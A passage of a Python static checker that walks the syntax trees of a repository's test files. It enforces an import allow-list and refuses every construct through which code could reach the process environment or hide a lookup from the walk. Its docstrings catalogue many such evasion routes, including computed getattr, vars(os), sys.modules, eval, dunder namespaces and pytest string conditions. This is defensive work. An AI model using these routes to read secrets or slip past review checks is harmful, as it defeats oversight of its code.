    "struct": frozenset({"pack", "unpack"}),
    "subprocess": frozenset({"TimeoutExpired", "run"}),
    "sys": frozenset({"argv", "dont_write_bytecode", "executable", "exit", "modules", "pycache_prefix",
                     "stderr", "stdlib_module_names"}),
    "tempfile": frozenset({"mkdtemp"}),
    "tokenize": frozenset({"COMMENT", "TokenError", "generate_tokens"}),
    "types": frozenset({"ModuleType", "SimpleNamespace"}),
    "yaml": frozenset({"SafeLoader", "YAMLError", "load_all", "safe_load_all"}),
    "yaml.constructor": frozenset({"ConstructorError"}),
    "yaml.resolver": frozenset({"BaseResolver"}),
    "zoneinfo": frozenset({"ZoneInfo"}),
}


def _callee_names(func):
    """Every name and attribute anywhere in a callee expression, through
    attributes, calls, subscripts, containers, operators, conditionals and
    lambdas: `[pytest.mark.skipif(reason="r")][0]` gives {"pytest", "mark",
    "skipif"}."""
    if func is None:
        return set()
    return {n.attr if isinstance(n, ast.Attribute) else n.id
            for n in ast.walk(func) if isinstance(n, (ast.Attribute, ast.Name))}


#: Builtins whose result the interpreter checks is a bool, an int or a float,
#: so it is never a string; every other function called by a bare name may hand
#: back one of the strings handed to it (max, min, next, abs, round).
_NON_STRING_CALLS = frozenset({"len", "bool", "int", "float", "isinstance", "issubclass",
                               "callable", "hasattr", "any", "all", "hash", "id"})


def _value_strings(node):
    """The string constants in an expression that can make its value: the
    expression itself; under a starred, tuple, list, set, dict value,
    conditional branch, boolean operation, unary operator other than `not`,
    binary operator, f-string, walrus or the container a subscript indexes;
    an argument or keyword of any function called by a bare name except those
    in _NON_STRING_CALLS, and the keys of a dict handed to one; a str method
    called on such a string, with its arguments, or called off the type
    (`str.strip(x)`) with its arguments; and a called lambda's body, defaults
    and arguments. Not a side of a comparison, the operand of `not` (which
    yields a bool), a subscript's key, a conditional's test, or an argument
    of a method called on anything else."""
    if isinstance(node, ast.Constant):
        return [node] if isinstance(node.value, (str, bytes)) else []
    if isinstance(node, (ast.Compare, ast.Lambda)):
        return []
    if isinstance(node, ast.UnaryOp) and isinstance(node.op, ast.Not):
        return []
    if isinstance(node, ast.Subscript):
        return _value_strings(node.value)
    if isinstance(node, ast.IfExp):
        return _value_strings(node.body) + _value_strings(node.orelse)
    if isinstance(node, ast.Dict):
        return [v for x in node.values for v in _value_strings(x)]
    if isinstance(node, ast.NamedExpr):
        return _value_strings(node.value)
    if isinstance(node, ast.Call):
        handed = list(node.args) + [k.value for k in node.keywords]
        if isinstance(node.func, ast.Name):
            if node.func.id in _NON_STRING_CALLS:
                return []
            keys = [k for a in handed if isinstance(a, ast.Dict) for k in a.keys if k is not None]
            return [v for a in handed + keys for v in _value_strings(a)]
        if isinstance(node.func, ast.Lambda):
            a = node.func.args
            return _value_strings(node.func.body) + [
                v for d in list(a.defaults) + [d for d in a.kw_defaults if d] for v in _value_strings(d)] + [
                v for h in handed for v in _value_strings(h)]
        if (isinstance(node.func, ast.Attribute) and isinstance(node.func.value, ast.Name)
                and node.func.value.id in ("str", "bytes")):
            return [v for a in handed for v in _value_strings(a)]
        if isinstance(node.func, ast.Attribute):
            receiver = _value_strings(node.func.value)
            return receiver + [v for a in handed for v in _value_strings(a)] if receiver else []
        return []
    return [v for child in ast.iter_child_nodes(node) for v in _value_strings(child)]


def _trusted(func, wanted):
    """The builtin `wanted` by its bare name, or monkeypatch's setattr or
    delattr. A method or a local function of the same name is another
    function; a file that rebinds one of the names is refused elsewhere."""
    return ((isinstance(func, ast.Name) and func.id == wanted)
            or (wanted in ("setattr", "delattr") and isinstance(func, ast.Attribute)
                and func.attr == wanted and isinstance(func.value, ast.Name)
                and func.value.id == "monkeypatch"))


def _names_what_it_touches(call, arg, module):
    """Whether a listed module handed to this call is named by what it reads:
    dir, hasattr, setattr and delattr with a literal name, and getattr with a
    literal name the module's entry lists."""
    if not (isinstance(call, ast.Call) and call.args and call.args[0] is arg):
        return False
    if _trusted(call.func, "dir") or _trusted(call.func, "hasattr"):
        return True
    literal = len(call.args) >= 2 and isinstance(call.args[1], ast.Constant)
    if _trusted(call.func, "setattr") or _trusted(call.func, "delattr"):
        return literal
    return (_trusted(call.func, "getattr") and literal
            and call.args[1].value in _IMPORTS_ALLOWED[module])


def _module_chain(module, at, parents, rel):
    """Findings for the attribute chain above `at`, which is the module
    `module`: each read must be on that module's entry or name a listed
    submodule, and the module itself is used only as an attribute receiver
    or by a call that names what it touches."""
    up = parents.get(at)
    while isinstance(up, ast.Attribute) and up.value is at:
        if "%s.%s" % (module, up.attr) in _IMPORTS_ALLOWED:
            module, at, up = "%s.%s" % (module, up.attr), up, parents.get(up)
            continue
        if up.attr not in _IMPORTS_ALLOWED[module]:
            return ["%s: %s.%s is not on the import list" % (rel, module, up.attr)]
        return []
    if not _names_what_it_touches(up, at, module):
        return ["%s uses the module %s as a value" % (rel, module)]
    return []



def _import_offenders(tree, rel):
    """Every import of a module _IMPORTS_ALLOWED does not list, every read
    of an attribute its entry does not name, every standard module taken out
    of one of the repository's own (imported from it, or read off it as an
    attribute spelled with the module's name), and every listed module used
    as a value other than by a call that names what it touches."""
    parents = {child: node for node in ast.walk(tree)
               for child in ast.iter_child_nodes(node)}
    bound, own, found = {}, {}, []
    for node in ast.walk(tree):
        if isinstance(node, (ast.Import, ast.ImportFrom)):
            # A class attribute bound by an import is read as `C.name`, which
            # no Name the walk tracks reaches.
            up = parents.get(node)
            while up is not None and not isinstance(
                    up, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef, ast.Lambda)):
                up = parents.get(up)
            if isinstance(up, ast.ClassDef):
                found.append("%s imports inside the class body of %s" % (rel, up.name))
        if isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name.split(".")[0] in _OWN_PACKAGES:
                    # `import a.b.c` binds `a`, so the module it imported is
                    # reached as the third attribute off it.
                    name = alias.asname or alias.name.split(".")[0]
                    own[name] = max(own.get(name, 0),
                                    0 if alias.asname else alias.name.count("."))
                    continue
                root = alias.name if alias.asname else alias.name.split(".")[0]
                if alias.name not in _IMPORTS_ALLOWED or root not in _IMPORTS_ALLOWED:
                    found.append("%s: the module %s is not on the import list"
                                 % (rel, alias.name))
                else:
                    bound[alias.asname or root] = root
        elif isinstance(node, ast.ImportFrom):
            module = node.module or ""
            if node.level or module.split(".")[0] in _OWN_PACKAGES:
                for alias in node.names:
                    own.setdefault(alias.asname or alias.name, 0)
                    if (alias.name in sys.stdlib_module_names or alias.name in _IMPORTS_ALLOWED
                            or alias.name in _MODULE_HOPS):
                        found.append("%s imports the module %s out of %s"
                                     % (rel, alias.name, module or "."))
                continue
            if module not in _IMPORTS_ALLOWED:
                found.append("%s: from %s, a module not on the import list"
                             % (rel, module))
                continue
            for alias in node.names:
                dotted = "%s.%s" % (module, alias.name)
                if dotted in _IMPORTS_ALLOWED:
                    bound[alias.asname or alias.name] = dotted
                elif alias.name not in _IMPORTS_ALLOWED[module]:
                    found.append("%s: %s from %s is not on the import list"
                                 % (rel, alias.name, module))
    for node in ast.walk(tree):
        if isinstance(node, ast.Name) and node.id in own and isinstance(node.ctx, ast.Load):
            # Up to the module the import names, an attribute may be a module
            # it imported; deeper ones are attributes of its objects, held to
            # the hop list and the import list at any depth.
            at, up, depth = node, parents.get(node), 0
            while isinstance(up, ast.Attribute) and up.value is at:
                if (up.attr in _MODULE_HOPS or up.attr in _IMPORTS_ALLOWED
                        or (depth <= own[node.id] and up.attr in sys.stdlib_module_names)):
                    found.append("%s: %s is a standard module reached through %s"
                                 % (rel, up.attr, ast.unparse(at)))
                    break
                at, up, depth = up, parents.get(up), depth + 1
        if (isinstance(node, ast.Name) and node.id in bound
                and isinstance(node.ctx, ast.Load)):
            found += _module_chain(bound[node.id], node, parents, rel)
            continue
        # A module read under a _MODULE_HOPS name as an attribute of anything
        # else (a loaded script, a class, a fixture's object, a module a
        # listed name hands back) is held to its own entry; an unlisted one is
        # refused. A store replaces the module there and reads nothing.
        if (isinstance(node, ast.Attribute) and node.attr in _MODULE_HOPS
                and isinstance(node.ctx, ast.Load)):
            receiver = node.value
            nested = False
            while isinstance(receiver, ast.Attribute):
                nested = nested or receiver.attr in _MODULE_HOPS
                receiver = receiver.value
            if nested or (isinstance(receiver, ast.Name)
                          and (receiver.id in bound or receiver.id in own)):
                continue
            if node.attr in _IMPORTS_ALLOWED:
                found += _module_chain(node.attr, node, parents, rel)
            else:
                found.append("%s reads the module %s off %s, an object the walk "
                             "does not follow" % (rel, node.attr, ast.unparse(node.value)))
    return found


def _scope(node, parents):
    """The dotted name of the functions and classes enclosing `node`."""
    names = []
    while node in parents:
        node = parents[node]
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef, ast.ClassDef)):
            names.append(node.name)
    return ".".join(reversed(names)) or "<module>"


def _a_mark_applied_where_it_is_made(call, parents):
    """Whether a skipif or xfail mark is made where pytest applies it: as a
    decorator, or as the value of `pytestmark`, or an element of it, assigned
    (with or without an annotation, the mark being the value and not the
    annotation) in a module's or a class's own body."""
    up, held = parents.get(call), call
    if any(call is d for d in getattr(up, "decorator_list", ())):
        return True
    if isinstance(up, (ast.List, ast.Tuple)):
        up, held = parents.get(up), up
    if (isinstance(up, ast.AnnAssign) and up.value is held
            and isinstance(parents.get(up), (ast.Module, ast.ClassDef))):
        return isinstance(up.target, ast.Name) and up.target.id == "pytestmark"
    if isinstance(up, ast.Assign) and isinstance(parents.get(up), (ast.Module, ast.ClassDef)):
        return all(isinstance(t, ast.Name) and t.id == "pytestmark" for t in up.targets)
    return False


def _lookup_offenders(tree, rel, used=None):
    """Every lookup in this module by a name the walk cannot read.

    The environment is reached either by an accessor's name, which the walk
    refuses wherever it is written, or by a lookup whose name is built at
    runtime. This refuses the second kind, in the spellings the walk's tests
    show, whatever object it is aimed at:
    getattr with a computed name, getattr itself as a value, vars, globals,
    locals, eval, exec, compile, __import__, the module table, frames,
    reflection helpers, code objects, format fields, a star import, a class
    pattern's attribute names, a dunder that hands back a namespace, and the
    modules that rebuild an object from a name in data. In the function it
    names, each expression _LOOKUPS_ALLOWED lists is taken and counted in
    `used`.
    """
    parents = {child: node for node in ast.walk(tree)
               for child in ast.iter_child_nodes(node)}
    builtin_names = {"__builtins__"} | {
        alias.asname or alias.name for node in ast.walk(tree)
        if isinstance(node, ast.Import) for alias in node.names
        if alias.name == "builtins"}
    fixture_names = {"fixture"} | {
        alias.asname for node in ast.walk(tree)
        if isinstance(node, ast.ImportFrom) and node.module == "pytest"
        for alias in node.names if alias.name == "fixture" and alias.asname}
    # The position of the monkeypatch parameter of each function this file
    # defines with one: counted after `self` or `cls` for a method that is not
    # a staticmethod, and registered under the class's name as well for its
    # __init__ or __new__, which a call of the class reaches.
    monkeypatch_slots = {}
    for node in ast.walk(tree):
        if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef)):
            positional = [a.arg for a in node.args.posonlyargs + node.args.args]
            if "monkeypatch" in positional + [a.arg for a in node.args.kwonlyargs]:
                slot = positional.index("monkeypatch") if "monkeypatch" in positional else None
                owner = parents.get(node)
                if (slot is not None and isinstance(owner, ast.ClassDef)
                        and not any(_is_named(d, "staticmethod") for d in node.decorator_list)):
                    slot -= 1
                monkeypatch_slots.setdefault(node.name, set()).add(slot)
                if isinstance(owner, ast.ClassDef) and node.name in ("__init__", "__new__"):
                    monkeypatch_slots.setdefault(owner.name, set()).add(slot)
    found = []

    def flag(node, what):
        key = (rel, _scope(node, parents), ast.unparse(node))
        if key in _LOOKUPS_ALLOWED:
            if used is not None:
                used[key] = used.get(key, 0) + 1
            return
        found.append("%s %s" % (rel, what))

    for node in ast.walk(tree):
        parent = parents.get(node)
        call = parent if isinstance(parent, ast.Call) and parent.func is node else None
        if (isinstance(node, ast.Name) and node.id == "hasattr" and call is not None
                and not (len(call.args) >= 2 and isinstance(call.args[1], ast.Constant)
                         and isinstance(call.args[1].value, str))):
            flag(call, "calls hasattr with a name computed at runtime")
        if (isinstance(node, ast.Name) and node.id == "hasattr" and call is None
                and isinstance(node.ctx, ast.Load)):
            flag(node, "uses hasattr as a value")
        if isinstance(node, ast.Name) and (node.id in _LOOKUP_CALLS
                                           or node.id == "__builtins__"):
            if node.id == "getattr" and call is not None and len(call.args) >= 2 \
                    and isinstance(call.args[1], ast.Constant):
                value = call.args[1].value
                if (value in _LOOKUP_ATTRS or value in _LOOKUP_CALLS
                        or (isinstance(value, str) and value.startswith("__")
                            and value not in _DUNDERS_READ)):
                    flag(call, "calls getattr for %r, a lookup by name" % (value,))
                elif value in _MODULE_HOPS:
                    flag(call, "calls getattr for the module %r" % (value,))
                elif value in _READ_WHERE_WRITTEN:
                    flag(call, "calls getattr for %r, a name the walk reads only where it is "
                               "written" % (value,))
                elif value in _STRING_TAKERS:
                    flag(call, "calls getattr for %r, which takes a string" % (value,))
            elif node.id == "getattr" and call is not None:
                flag(call, "calls getattr with a name computed at runtime")
            elif call is not None:
                flag(call, "calls %s, a lookup by a name it cannot read" % node.id)
            else:
                flag(node, "uses %s as a value" % node.id)
        elif isinstance(node, ast.Attribute):
            if node.attr in _LOOKUP_ATTRS and not (node.attr == "modules" and call is not None):
                flag(parent if isinstance(parent, ast.Call) else node,
                     "reads .%s, a lookup by a name it cannot read" % node.attr)
            elif node.attr in _LOOKUP_CALLS and (
                    node.attr != "compile"
                    or (isinstance(node.value, ast.Name) and node.value.id in builtin_names)):
                flag(node, "reads builtins.%s" % node.attr)
            elif (node.attr.startswith("__") and node.attr.endswith("__")
                    and node.attr not in _DUNDERS_READ
                    and not (node.attr in _SUPER_DUNDERS and isinstance(node.value, ast.Call)
                             and _is_named(node.value.func, "super"))):
                flag(node, "reads the dunder %s, a namespace by another door" % node.attr)
            if (node.attr.startswith("__") and node.attr.endswith("__")
                    and not isinstance(node.ctx, ast.Load)):
                flag(node, "assigns the dunder %s" % node.attr)
        elif isinstance(node, ast.ImportFrom):
            if any(alias.name == "*" for alias in node.names):
                flag(node, "imports * from %s" % node.module)
            for alias in node.names:
                if alias.name in _LOOKUP_ATTRS or alias.name in _LOOKUP_CALLS:
                    flag(node, "imports %s" % alias.name)
            module = node.module or ""
            if (module.split(".")[0] in _LOOKUP_MODULES or module in _LOOKUP_MODULES
                    or any("%s.%s" % (module, a.name) in _LOOKUP_MODULES for a in node.names)):
                flag(node, "imports %s" % module)
        elif isinstance(node, ast.Import):
            for alias in node.names:
                if alias.name.split(".")[0] in _LOOKUP_MODULES or alias.name in _LOOKUP_MODULES:
                    flag(node, "imports %s" % alias.name)
        if (isinstance(node, ast.Attribute) and node.attr == "format" and call is not None
                and not (isinstance(node.value, ast.Constant) and isinstance(node.value.value, str)
                         and not re.search(r"\{[^{}!:]*[.\[]", node.value.value))):
            flag(call, "formats fields named by a string it cannot read")
        elif isinstance(node, ast.Attribute) and node.attr == "format" and call is None:
            flag(node, "takes .format as a value, whose fields it cannot read")
        # pytest evaluates a string condition, and inspect a string annotation.
        callee = _callee_names(node.func) if isinstance(node, ast.Call) else set()
        if (callee & {"skipif", "xfail"}
                and not (isinstance(node.func, ast.Attribute) and node.func.attr == "xfail"
                         and isinstance(node.func.value, ast.Name)
                         and node.func.value.id == "pytest")
                and any(_value_strings(arg)
                        for arg in list(node.args) + [k.value for k in node.keywords
                                                      if k.arg in ("condition", None)])):
            flag(node, "hands pytest a condition string, which it evaluates")
        if (callee & {"skipif", "xfail", "parametrize", "usefixtures", "filterwarnings"}
                and not (isinstance(node.func, ast.Attribute) and node.func.attr == "xfail"
                         and isinstance(node.func.value, ast.Name)
                         and node.func.value.id == "pytest")
                and not _a_mark_applied_where_it_is_made(node, parents)):
            flag(node, "makes a mark it does not apply where it is made, so what it is handed "
                       "later is out of sight")
        if (isinstance(node, ast.Constant) and node.value == "pytestmark"
                and isinstance(parent, (ast.Subscript, ast.Call, ast.keyword))):
            flag(node, "names pytestmark in a string")
        if (isinstance(node, ast.ImportFrom) and node.module == "inspect"
                and any(a.name == "signature" and a.asname not in (None, "signature")
                        for a in node.names)):
            flag(node, "imports inspect.signature under another name")
        if (isinstance(node, ast.Name) and node.id == "signature" and call is None
                and isinstance(node.ctx, ast.Load)):
            flag(node, "uses signature as a value")
        # A closure's globals and builtins hold whatever its module imported;
        # only its nonlocals are read.
        if "getclosurevars" in callee and not (isinstance(parent, ast.Attribute)
                                               and parent.attr == "nonlocals"):
            flag(node, "reads getclosurevars for more than its nonlocals")
        if (isinstance(node, (ast.Name, ast.Attribute)) and call is None
                and isinstance(node.ctx, ast.Load)
                and (node.id if isinstance(node, ast.Name) else node.attr) == "getclosurevars"):
            flag(node, "uses getclosurevars as a value")
        if (isinstance(node, ast.ImportFrom) and node.module == "inspect"
                and any(a.name == "getclosurevars" and a.asname not in (None, "getclosurevars")
                        for a in node.names)):
            flag(node, "imports inspect.getclosurevars under another name")
        # With eval_str a string annotation is evaluated in the function's
        # globals; only the plain read, one argument and no keyword, is allowed.
        if (isinstance(node, (ast.Name, ast.Attribute)) and isinstance(node.ctx, ast.Load)
                and (node.id if isinstance(node, ast.Name) else node.attr) == "get_annotations"
                and (call is None or call.keywords or len(call.args) != 1)):
            flag(node, "uses get_annotations other than as a one-argument call")
        # pytest reads pytestmark; nothing in the tree does, so a mark held
        # there is never handed anything later.
        if ((isinstance(node, ast.Name) and node.id == "pytestmark"
             and not isinstance(node.ctx, ast.Store))
                or (isinstance(node, ast.Attribute) and node.attr == "pytestmark")
                or (isinstance(node, (ast.Import, ast.ImportFrom))
                    and any("pytestmark" in (a.asname, a.name.split(".")[-1]) for a in node.names))):
            flag(node, "reads pytestmark, which only pytest reads")
        # A mark or a fixture method taken as a value is called where the walk
        # cannot see what it is handed.
        if (isinstance(node, ast.Attribute) and node.attr in _STRING_TAKING_METHODS
                and isinstance(node.ctx, ast.Load) and call is None):
            flag(node, "takes .%s as a value, which is called out of sight" % node.attr)
        # pytest imports the module a warning filter's category names.
        if "filterwarnings" in callee and any(
                isinstance(v, ast.Constant) and isinstance(v.value, str)
                and "." in (v.value.split(":") + ["", ""])[2]
                for arg in list(node.args) + [k.value for k in node.keywords]
                for v in ast.walk(arg)):
            flag(node, "names a warning category by module, which pytest imports")
        if "filterwarnings" in callee and any(
                not (isinstance(v, ast.Constant) and isinstance(v.value, str))
                for v in list(node.args) + [k.value for k in node.keywords]):
            flag(node, "builds a warning filter out of anything but one string literal")
        if ("addinivalue_line" in callee and any(
                isinstance(v, ast.Constant) and v.value == "filterwarnings"
                for a in list(node.args) + [k.value for k in node.keywords]
                for v in ast.walk(a))):
            flag(node, "adds a warning filter by name, whose module pytest imports")
        if ((isinstance(node, ast.keyword) and node.arg == "eval_str")
                or (isinstance(node, ast.Constant) and node.value == "eval_str"
                    and not isinstance(parent, ast.Compare))
                or (isinstance(node, ast.Call) and "signature" in callee
                    and any(k.arg is None for k in node.keywords))):
            flag(node, "asks for string annotations to be evaluated, or may")
        # pytest hands a fixture registered under a trusted name, or a
        # parametrized value, to the parameter of that name.
        if (isinstance(node, ast.Call) and callee & (fixture_names | {"parametrize"})
                and any(isinstance(v, ast.Constant) and isinstance(v.value, str)
                        and "monkeypatch" in re.split(r"[\s,]+", v.value)
                        for a in list(node.args) + [k.value for k in node.keywords]
                        for v in ast.walk(a))):
            flag(node, "registers a fixture under monkeypatch, or parametrizes it, a name "
                       "the walk trusts")
        if isinstance(node, ast.Call) and callee & (fixture_names | {"parametrize"}):
            names = ([k.value for k in node.keywords if k.arg in ("name", None)]
                     if callee & fixture_names else
                     node.args[:1] + [k.value for k in node.keywords if k.arg in ("argnames", None)])
            for v in names:
                parts = v.elts if isinstance(v, (ast.Tuple, ast.List)) else [v]
                if not all(isinstance(e, ast.Constant) and isinstance(e.value, str) for e in parts):
                    flag(node, "names a fixture or a parametrized argument by anything but "
                               "string literals")
                    break
        # pytest.fixture is refused as a value except where it decorates or is
        # called; getattr for it is refused above.
        if (isinstance(node, (ast.Attribute, ast.Name))
                and (node.attr if isinstance(node, ast.Attribute) else node.id) in fixture_names
                and isinstance(node.ctx, ast.Load) and call is None
                and not any(node is d for d in getattr(parent, "decorator_list", ()))
                and (isinstance(node, ast.Name) or _is_named(node.value, "pytest"))):
            flag(node, "takes pytest.fixture as a value, which registers fixtures out of sight")
        if isinstance(node, ast.keyword) and (node.arg or "").startswith("co_"):
            flag(node, "rebuilds a code object's %s" % node.arg)
        # Module imports by a string: pytest_plugins, and a dotted monkeypatch target.
        if isinstance(node, ast.Name) and node.id == "pytest_plugins":
            flag(node, "names pytest plugins, which pytest imports by name")
        if (isinstance(node, ast.Call) and isinstance(node.func, ast.Attribute)
                and node.func.attr in ("setattr", "delattr", "setitem", "delitem")
                and ((node.args and _value_strings(node.args[0]))
                     or any(k.arg in ("target", "name", None) for k in node.keywords))):
            flag(node, "names its target by a string, which is imported by name")
        # A file that rebinds a trusted builtin's name decides what the walk trusts.
        bound_name = (node.id if isinstance(node, ast.Name) and not isinstance(node.ctx, ast.Load)
                      else node.attr if isinstance(node, ast.Attribute)
                      and not isinstance(node.ctx, ast.Load)
                      else node.name if isinstance(node, (ast.FunctionDef, ast.AsyncFunctionDef,
                                                          ast.ClassDef))
                      else node.arg if isinstance(node, ast.arg)
                      else (node.asname or node.name) if isinstance(node, ast.alias)
                      else node.name if isinstance(node, (ast.ExceptHandler, ast.MatchAs,
                                                          ast.MatchStar))
                      else node.rest if isinstance(node, ast.MatchMapping)
                      else node.args[1].value
                      if (isinstance(node, ast.Call) and len(node.args) >= 2
                          and isinstance(node.args[1], ast.Constant)
                          and (_trusted(node.func, "setattr") or _trusted(node.func, "delattr")))
                      else None)
        if bound_name in _NAMING_CALLS:
            flag(node, "rebinds %s, a name the walk trusts" % bound_name)
        elif (bound_name in _NON_STRING_CALLS
                and not (isinstance(node, ast.Attribute)
                         and not (isinstance(node.value, ast.Name)
                                  and node.value.id in builtin_names))
                and not (isinstance(node, ast.Call)
                         and not (isinstance(node.args[0], ast.Name)
                                  and node.args[0].id in builtin_names)
                         and not (isinstance(node.args[0], ast.Attribute)
                                  and node.args[0].attr == "builtins"))):
            flag(node, "rebinds %s, a builtin the condition rule trusts" % bound_name)
        # monkeypatch is trusted as pytest's fixture, which only a parameter binds.
        if bound_name == "monkeypatch" and not isinstance(node, ast.arg):
            flag(node, "rebinds monkeypatch, a name the walk trusts")
        # pytest.xfail is read as pytest's own only where `import pytest` binds pytest.
        if bound_name == "pytest" and not (isinstance(node, ast.alias)
                                            and node.name == "pytest" and node.asname is None):
            flag(node, "rebinds pytest, a name the walk trusts")
        if (isinstance(node, ast.Name) and node.id in builtin_names
                and isinstance(node.ctx, ast.Load)
                and not (isinstance(parent, ast.Attribute) and parent.value is node)
                and not isinstance(parent, (ast.Call, ast.keyword))):
            flag(node, "uses the builtins module as a value")
        if isinstance(node, ast.MatchClass) and (node.kwd_attrs or node.patterns):
            flag(node, "matches attributes by name in a class pattern")
        # pytest hands its fixture to a parameter with no default, of a
        # function it calls itself; a lambda is called only by the file.
        if isinstance(node, ast.arguments):
            positional = node.posonlyargs + node.args
            defaulted = positional[len(positional) - len(node.defaults):] if node.defaults else []
            defaulted += [a for a, d in zip(node.kwonlyargs, node.kw_defaults) if d is not None]
            if any(a.arg == "monkeypatch" for a in defaulted):
                flag(node, "gives monkeypatch a default, which pytest does not replace")
            if (isinstance(parent, ast.Lambda) and any(
                    a.arg == "monkeypatch" for a in positional + node.kwonlyargs)):
                flag(parent, "takes monkeypatch as a lambda's parameter, whose calls it does not follow")
        # A function trusting its monkeypatch parameter is handed pytest's
        # fixture only where each call passes the name monkeypatch to it.
        referenced = (node.id if isinstance(node, ast.Name) and isinstance(node.ctx, ast.Load)
                      else node.attr if isinstance(node, ast.Attribute)
                      and isinstance(node.ctx, ast.Load) else None)
        if referenced in monkeypatch_slots:
            if call is None:
                flag(node, "uses %s, which trusts its monkeypatch parameter, as a value"
                     % referenced)
            elif not all(
                    any(isinstance(k.value, ast.Name) and k.value.id == "monkeypatch"
                        for k in call.keywords if k.arg == "monkeypatch")
                    or (slot is not None and slot < len(call.args)
                        and isinstance(call.args[slot], ast.Name)
                        and call.args[slot].id == "monkeypatch")
                    for slot in monkeypatch_slots[referenced]):
                flag(call, "calls %s, which trusts its monkeypatch parameter, without "
                           "handing it monkeypatch" % referenced)
    return found


def _environment_offenders(source, rel, used=None):
    """The ways this module's source can reach the process environment that
    the rules below refuse; SECURITY.md says which ways they do not.

    The accessor's names, an `os.path.expandvars`, the name spelled as a
    string constant, an import of either from os or the platform module
    (posix, nt), the module's namespace taken whole (`vars(os)`, any dunder
    attribute of it), and the module handed as a value to any call, such as
    `getattr` with a computed name, `operator.attrgetter(...)(os)` or
    `inspect.getmembers(os)`, where "the module" is a name an import binds to
    it or `sys.modules[...]`. Only `dir`, `hasattr`, and `getattr`, `setattr`
    and `delattr` with a literal name take it, because those name what they
    touch. A lookup by a name the walk cannot read, in each spelling the
    walk's tests show, is refused on any object (_lookup_offenders); an
    import, and a module reached off another object under a name the hop rule
    lists, is held to what _IMPORTS_ALLOWED lists for that module
    (_import_offenders).
    """
    tree = ast.parse(source)
    # Every Name this file binds to the os MODULE, which is what the
    # computed-attribute rule below has to be asked about. `import os as
    # _o` binds the capability to a name the rule would not otherwise know.
    os_names = _os_bindings(tree)
    _parents = {child: node for node in ast.walk(tree)
                for child in ast.iter_child_nodes(node)}
    offenders = []
    for node in ast.walk(tree):
        if isinstance(node, ast.ImportFrom) \
                and (node.module or "").split(".")[0] in _OS_MODULES:
            for alias in node.names:
                if alias.name in _ENVIRONMENT_READERS:
                    offenders.append("%s imports os.%s" % (rel, alias.name))
        name = (node.attr if isinstance(node, ast.Attribute)
                else node.id if isinstance(node, ast.Name) else None)
        if name in _ENVIRONMENT_READERS:
            offenders.append("%s names %s" % (rel, name))
        # `sys.modules[__name__]` is read as the module itself, which holds
        # only while nothing rebinds `__name__`.
        if ((isinstance(node, ast.Name) and node.id == "__name__"
                and not isinstance(node.ctx, ast.Load))
                or (isinstance(node, ast.alias) and node.asname == "__name__")
                or (isinstance(node, ast.arg) and node.arg == "__name__")):
            offenders.append("%s rebinds __name__" % rel)
        # The name as a string reaches it through any lookup that takes
        # one: getattr, vars(os)[...], os.__dict__[...].
        if isinstance(node, ast.Constant) and (
                node.value in _ENVIRONMENT_READERS
                or (isinstance(node.value, str)
                    and re.fullmatch(r"[\w.]+(?::[\w.]+)?", node.value)
                    and set(re.split(r"[.:]", node.value)) & _ENVIRONMENT_READERS)):
            offenders.append("%s spells %r as a string" % (rel, node.value))
        # The module's whole namespace, which a computed key then reads.
        if (isinstance(node, ast.Attribute) and node.attr == "__dict__"
                and _reaches_os(node.value, os_names)):
            offenders.append("%s takes the os module's __dict__" % rel)
        if (isinstance(node, ast.Call) and _is_named(node.func, "vars")
                and node.args and _reaches_os(node.args[0], os_names)):
            offenders.append("%s takes vars() of the os module" % rel)
        # Any dunder attribute of the module: __getattribute__, __dict__,
        # __getattr__ and the rest each hand back what a name selects.
        if (isinstance(node, ast.Attribute) and node.attr.startswith("__")
                and _reaches_os(node.value, os_names)):
            offenders.append("%s reads %s of the os module" % (rel, node.attr))
        # The module used as a value anywhere but as the receiver of an
        # attribute or an argument (judged below): assigned, annotated,
        # walrus-bound, a default, a loop target's source, inside a container.
        if (isinstance(node, ast.Name) and node.id in os_names
                and isinstance(node.ctx, ast.Load)):
            up = _parents.get(node)
            if not ((isinstance(up, ast.Attribute) and up.value is node)
                    or isinstance(up, (ast.Call, ast.keyword))):
                offenders.append("%s uses the os module as a value" % rel)
        # The module handed to a call as a value: whatever receives it can
        # read any attribute by a name built at runtime.
        if isinstance(node, ast.Call):
            values = list(node.args) + [k.value for k in node.keywords]
            names_only = (
                _trusted(node.func, "dir") or _trusted(node.func, "hasattr")
                or ((_trusted(node.func, "getattr") or _trusted(node.func, "setattr")
                     or _trusted(node.func, "delattr"))
                    and len(node.args) >= 2
                    and isinstance(node.args[1], ast.Constant)))
            if not names_only and any(_reaches_os(v, os_names) for v in values):
                offenders.append("%s hands the os module to a call" % rel)
    return offenders + _import_offenders(tree, rel) + _lookup_offenders(tree, rel, used)


def _path_walk(root):
    """Path.walk's top-down (folder, folder names, file names) triples, which
    Python 3.11 lacks: a caller may prune the folder names in place, and a
    symlinked folder is listed with the files and not entered."""
    todo = [root]
    while todo:
        folder = todo.pop()
        entries = sorted(folder.iterdir())
        dirs = [e.name for e in entries if e.is_dir() and not e.is_symlink()]
        files = [e.name for e in entries if not (e.is_dir() and not e.is_symlink())]
        yield folder, dirs, files
        todo.extend(folder / d for d in reversed(dirs))


def _walk_misses(root, walked):
    """The .py files of `root` that `walked` and an independent walk,
    pruning only the top-level .venv, .git and .results_rebuild* folders,
    disagree about."""
    expected = set()
    for folder, dirs, files in _path_walk(root):
        if folder == root:
            dirs[:] = [d for d in dirs if d not in {".venv", ".git"}
                       and not d.startswith(".results_rebuild")]
        expected |= {folder / f for f in files if f.endswith(".py")}
    return sorted(str(p.relative_to(root)) for p in expected ^ set(walked))


def _sourceless_modules(root):
    """The files outside the top-level .venv, .git and .results_rebuild*
    folders that Python imports without a .py beside them, which the walk
    does not read: a compiled or extension module anywhere but __pycache__;
    in __pycache__, every extension module (`h.cpython-313-x86_64-linux-gnu.so`,
    imported as `pkg.__pycache__.h`) and a bytecode file named as a module
    (`hidden.pyc`) rather than as a cache entry (`a.cpython-313.pyc`)."""
    found = []
    for folder, dirs, files in _path_walk(root):
        if folder == root:
            dirs[:] = [d for d in dirs if d not in {".venv", ".git"}
                       and not d.startswith(".results_rebuild")]
        cache = folder.name == "__pycache__"
        found += [str((folder / f).relative_to(root)) for f in files
                  if f.endswith((".pyc", ".pyo", ".so", ".pyd"))
                  and not (cache and f.endswith((".pyc", ".pyo"))
                           and not f.split(".")[0].isidentifier())
